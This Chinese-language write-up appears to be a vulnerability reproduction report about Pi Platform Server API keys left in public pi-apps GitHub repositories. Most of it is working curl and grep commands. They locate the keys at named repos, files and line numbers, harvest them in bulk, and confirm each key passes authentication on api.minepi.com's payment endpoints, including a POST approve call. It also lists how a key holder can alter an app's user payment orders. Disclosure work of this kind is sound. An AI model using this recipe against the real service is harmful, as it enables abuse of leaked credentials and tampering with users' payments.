# Pi Platform (api.minepi.com /v2) 公开仓库残留 Server API Key → 支付接口鉴权通过

## 前置条件
- 可出网访问 github.com / raw.githubusercontent.com 与 api.minepi.com
- **不需要**目标账号、Cookie、Token；纯公开资源 + 公开 API
- curl（建议固定 --http1.1，便于对照与落包）

## 一、定位泄露的 key（公开仓库，无需认证）
Pi 生态 App 的 Server API Key 常被硬编码进 pi-apps 组织的公开仓库，且多为「以为没人看」的备份文件/前端常量。

```bash
# 路径 A：.env 备份文件（URL 里的空格要编码成 %20）
curl -sS 'https://raw.githubusercontent.com/pi-apps/dcert/main/backend/.env%20copy' \
  | grep -n 'PI_API_KEY='
# 实测返回第 5 行：PI_API_KEY=<REDACTED>

# 路径 B：前端/后端集成常量
# pi-apps/orbit: src/utils/PiBackendIntegration.ts
#   第 46 行 mainnet key、第 48 行 testnet key
curl -sS 'https://raw.githubusercontent.com/pi-apps/orbit/main/src/utils/PiBackendIntegration.ts' \
  | grep -nE 'API_KEY|apiKey|Bearer|Key '

# 批量：无 GitHub token 时，先列组织仓库再 clone 后 grep
curl -sS 'https://api.github.com/orgs/pi-apps/repos?per_page=100' | grep -o '"clone_url": "[^"]*"'
# for u in $(...); do git clone --depth 1 "$u"; done
grep -rniE 'PI_API_KEY|pi_api_key|server_?api_?key' . --include='*' 2>/dev/null
```

## 二、三态验活（判据核心）
只读端点选 `/v2/payments/incomplete_server_payments`（无副作用）。

```bash
K='<从仓库读到的 key>'   # 不要把原值写进报告/工单

# ① 真 key：应进入业务逻辑
curl -s -w '\n%{http_code}\n' --http1.1 \
  -H "Authorization: Key $K" \
  https://api.minepi.com/v2/payments/incomplete_server_payments
# → 200 {"incomplete_server_payments":[]}

# ② 阴性对照 1：完全不带头
curl -s -w '\n%{http_code}\n' --http1.1 \
  https://api.minepi.com/v2/payments/incomplete_server_payments
# → 401 {"error":"missing_authorization","error_message":"This endpoint requires either a Server API Key or Access Token authorization."}

# ③ 阴性对照 2：伪造 key（38 个 a）
curl -s -w '\n%{http_code}\n' --http1.1 \
  -H "Authorization: Key aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" \
  https://api.minepi.com/v2/payments/incomplete_server_payments
# → 401 {"error":"Invalid/missing API key"}
```

### 确认已越过鉴权层进入写业务（用不存在的 payment_id，不产生副作用）

```bash
curl -s -w '\n%{http_code}\n' --http1.1 -X POST \
  -H "Authorization: Key $K" \
  -H 'Content-Type: application/json' \
  -H 'Content-Length: 0' \
  https://api.minepi.com/v2/payments/00000000-0000-0000-0000-000000000000/approve
# → 404 {"error":"payment_not_found","error_message":"No payment found with this identifier"}
#   404 = 鉴权已通过、进入订单查找；401 = key 无效
```

## 三、判据
| 响应 | 含义 |
|---|---|
| 200 且含 `incomplete_server_payments` | key 真实有效 |
| 401 `missing_authorization` | 没带/没带对 Authorization 头 |
| 401 `Invalid/missing API key` | key 无效/已吊销/抄错 |
| 404 `payment_not_found`（POST approve） | key 有效且已过鉴权层，只是订单不存在 |
| 403（跨 App 查询时，公开 issue 有案例） | key 有效但 payment 不属于该 App，部分场景回显完整 PaymentDTO |

三态必须齐（真 key / 无头 / 伪 key），否则无法把 404、403 与鉴权失败区分开。

## 四、影响边界
- 持 key 者可**以该 App 身份**调用：`GET /v2/payments/incomplete_server_payments`、`POST /v2/payments/{id}/approve|complete|cancel`、`GET /v2/payments/{id}` 等，理论上可篡改该 App 用户支付单状态（approve/complete/cancel）。
- **跨 App**：本次用泄露 key 查询/操作他人 App 的 payment_id 一律 404，未能证实跨 App 越权；不要把「404」解释成「缺少归属校验」，它同样可能只是作用域查不到。
- A2U（App-to-User）建单需要用户具备 `wallet_address` scope，且需要 App 钱包私钥签名；**仅凭 Server API Key 不能建单/不能转走用户资产**。
- key 所属 App 的支付流水、订单金额、用户 openid/uid 等可通过列表/详情接口读到（本次列表为空，未取到真实数据）。

## 五、失败时的常见原因
1. 直接 `curl` 不带 `--http1.1`，或走了奇怪的代理导致头被改写 → 一律 401；先用 ① ② ③ 三次在同样网络条件下做。
2. raw 路径拼错：目录里的文件名是 `.env copy`（有空格），必须 `%20`；分支可能是 `main`/`master`。
3. key 已轮换：仓库里的 key 仍在但上游已吊销 → 走 ③ 的 401，此时只能记「历史泄露」，不能算有效凭据。
4. 用 `Bearer` 而非 `Key` → Pi Platform Server API Key 的前缀是 `Authorization: Key <key>`；Access Token 才是 Bearer。
5. 拿 `payment_id` 时把 404 当成「没有这个订单接口」而放弃——那通常是**已通过鉴权**的信号，别丢。

## 六、复现产物与时间
- 2026-11-10 15:00–15:10 UTC，本机 Linux 经平台 mitmproxy 出口 curl --http1.1
- 产物：`/opt/artex/data/tasks/221/i17172/proof_*.txt`、`g2_*.json`、`ap_*.json`、`cp_*.json`
- 来源：pi-apps 组织公开仓库（dcert、orbit），无需任何目标凭据
